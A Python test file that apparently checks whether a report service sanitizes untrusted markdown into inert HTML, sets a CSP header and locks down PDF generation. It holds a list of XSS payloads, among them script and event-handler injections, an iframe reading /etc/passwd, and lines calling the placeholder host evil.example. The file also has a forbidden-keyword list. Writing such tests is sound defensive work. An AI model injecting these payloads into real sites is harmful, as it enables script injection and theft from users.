"""Reports contain untrusted content; the rendered HTML must be inert."""

import pytest
from fastapi.testclient import TestClient

import src.api.app as app_module
from src.agents.report import ReportAgent
from src.core.html_utils import REPORT_CSP, markdown_to_safe_body, render_report_html

ATTACKS = [
    "<script>alert(document.domain)</script>",
    "<img src=x onerror=alert(1)>",
    "<iframe src='file:///etc/passwd'></iframe>",
    "[click](javascript:alert(1))",
    "<a href='javascript:alert(1)' onclick='x()'>x</a>",
    "<svg onload=alert(1)>",
    "<style>@import 'http://evil.example/x.css'</style>",
    "<form action='http://evil.example'><input name=a></form>",
    "<meta http-equiv='refresh' content='0;url=http://evil.example'>",
]
FORBIDDEN = ["<script", "onerror", "onclick", "onload", "javascript:", "<iframe", "<img", "<svg", "<form", "<meta http", "@import"]


@pytest.mark.parametrize("payload", ATTACKS)
def test_report_html_is_sanitized(payload):
    html = ReportAgent()._convert_markdown_to_html(f"# T\n\n- point {payload}\n\n{payload}\n", title="t")
    lowered = html.lower()
    for bad in FORBIDDEN:
        assert bad not in lowered, (payload, bad)


def test_legitimate_formatting_survives():
    body = markdown_to_safe_body("# H\n\n**bold** and `code`\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n[ok](https://example.com)")
    for tag in ("<h1>", "<strong>", "<code>", "<table>", 'href="https://example.com"'):
        assert tag in body
    assert 'rel="noopener noreferrer nofollow"' in body and 'target="_blank"' in body


def test_title_is_escaped():
    assert "<script>" not in render_report_html("x", title="</title><script>alert(1)</script>")


def test_view_endpoint_sets_csp_and_serves_sanitized_html(tmp_path, monkeypatch):
    reports = tmp_path / "reports"
    reports.mkdir(exist_ok=True)
    (reports / "r.md").write_text("# R\n\n<script>alert(1)</script>", encoding="utf-8")
    monkeypatch.setattr(app_module, "REPORTS_DIR", reports)
    r = TestClient(app_module.app).get("/reports/view/r.md?format=html")
    assert r.status_code == 200
    assert r.headers["content-security-policy"] == REPORT_CSP
    assert "<script" not in r.text.lower()


def test_raw_reports_directory_is_not_mounted():
    paths = {getattr(r, "path", "") for r in app_module.app.routes}
    assert "/static/reports" not in paths


def test_pdf_generator_disables_scripts_and_local_files():
    from src.pdf.pdf_generator import PDF_OPTIONS

    assert "disable-javascript" in PDF_OPTIONS and "disable-local-file-access" in PDF_OPTIONS
